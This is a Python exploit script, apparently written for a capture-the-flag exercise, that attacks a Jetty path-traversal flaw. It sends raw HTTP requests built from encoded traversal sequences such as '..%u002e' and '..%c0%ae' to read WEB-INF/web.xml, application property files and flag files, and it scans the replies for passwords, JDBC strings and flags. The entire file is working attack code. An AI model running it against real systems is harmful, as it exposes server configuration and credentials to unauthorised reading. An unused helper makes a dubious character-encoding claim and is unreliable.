#!/usr/bin/env python3
"""02 园区网关：Jetty `%u002e` 路径穿越（原始 socket 发送，不重新编码）。

用法：
    python3 tools/t2_jetty.py --base http://10.0.0.3:8080 --dry-run
    python3 tools/t2_jetty.py --base http://10.0.0.3:8080
"""

from __future__ import annotations

import argparse
import json
import os
import re
import socket
import ssl
from urllib.parse import urlsplit

FLAG_RE = re.compile(r"[A-Za-z0-9_]{1,24}\{[^}\s]{4,200}\}")

PREFIXES = ["", "/doc", "/docs", "/static", "/files", "/download", "/assets", "/app", "/portal"]
TRAVERSALS = ["..%u002e", "..%252e", "..%c0%ae", "%2e%2e/", "..%uff0e"]
TARGETS = [
    "WEB-INF/web.xml",
    "WEB-INF/classes/application.properties",
    "WEB-INF/classes/application.yml",
    "..%u002e/..%u002e/flag",
    "flag.txt",
    "/flag",
    "META-INF/MANIFEST.MF",
]


def raw_request(host: str, port: int, path: str, use_tls: bool, timeout: float = 6.0) -> str:
    """按原始字节发送，path 里允许非 ASCII（UTF-8 编码后直发）。"""
    payload = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "User-Agent: arena/1.0\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n\r\n"
    ).encode("utf-8")
    sock = socket.create_connection((host, port), timeout=timeout)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    with sock:
        sock.sendall(payload)
        chunks = []
        while True:
            try:
                buf = sock.recv(8192)
            except socket.timeout:
                break
            if not buf:
                break
            chunks.append(buf)
            if sum(len(c) for c in chunks) > 200_000:
                break
    return b"".join(chunks).decode("utf-8", "replace")


def shell_encoded(value: str) -> str:
    """把 `..` 里的点换成汉字低字节编码（阮=0x2e 严=0x25 灵=0x75）。"""
    return value.replace("%", "严").replace(".", "阮")


def looks_interesting(text: str) -> bool:
    lower = text.lower()
    return any(k in lower for k in ("web-inf", "<web-app", "context", "spring", "datasource",
                                    "password", "jdbc:", "flag{", "class ", "maven"))


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=os.environ.get("TARGET_ENDPOINT", "").strip())
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--max", type=int, default=24)
    args = ap.parse_args()
    base = (args.base or "").strip()
    if not base:
        print(json.dumps({"error": "no --base and TARGET_ENDPOINT empty"}))
        return 2
    parts = urlsplit(base if "://" in base else "http://" + base)
    host = parts.hostname or ""
    port = parts.port or (443 if parts.scheme == "https" else 80)
    use_tls = parts.scheme == "https"
    print(json.dumps({"target": f"{host}:{port}", "tls": use_tls}, ensure_ascii=False))

    tried = 0
    hits: list[dict[str, object]] = []
    flags: list[str] = []
    for prefix in PREFIXES:
        for trav in TRAVERSALS:
            for tail in TARGETS:
                path = f"{prefix}/{trav}/{tail}"
                if args.dry_run:
                    print(f"[dry] GET {path!r}")
                    tried += 1
                    if tried >= args.max:
                        return 0
                    continue
                try:
                    body = raw_request(host, port, path, use_tls)
                except Exception as exc:  # noqa: BLE001
                    print(f"[skip] {path}: {type(exc).__name__}")
                    continue
                tried += 1
                status_line = body.split("\r\n", 1)[0]
                flags.extend(FLAG_RE.findall(body))
                if body and ("200" in status_line or looks_interesting(body)):
                    head = body[body.find("\r\n\r\n") + 4:][:400]
                    hits.append({"path": path, "status": status_line, "head": head})
                    print(json.dumps(hits[-1], ensure_ascii=False))
                    if looks_interesting(body):
                        break
                if tried >= args.max:
                    print(json.dumps({"tried": tried, "hits": len(hits), "flags": flags},
                                     ensure_ascii=False))
                    return 0
    print(json.dumps({"tried": tried, "hits": len(hits), "flags": flags}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
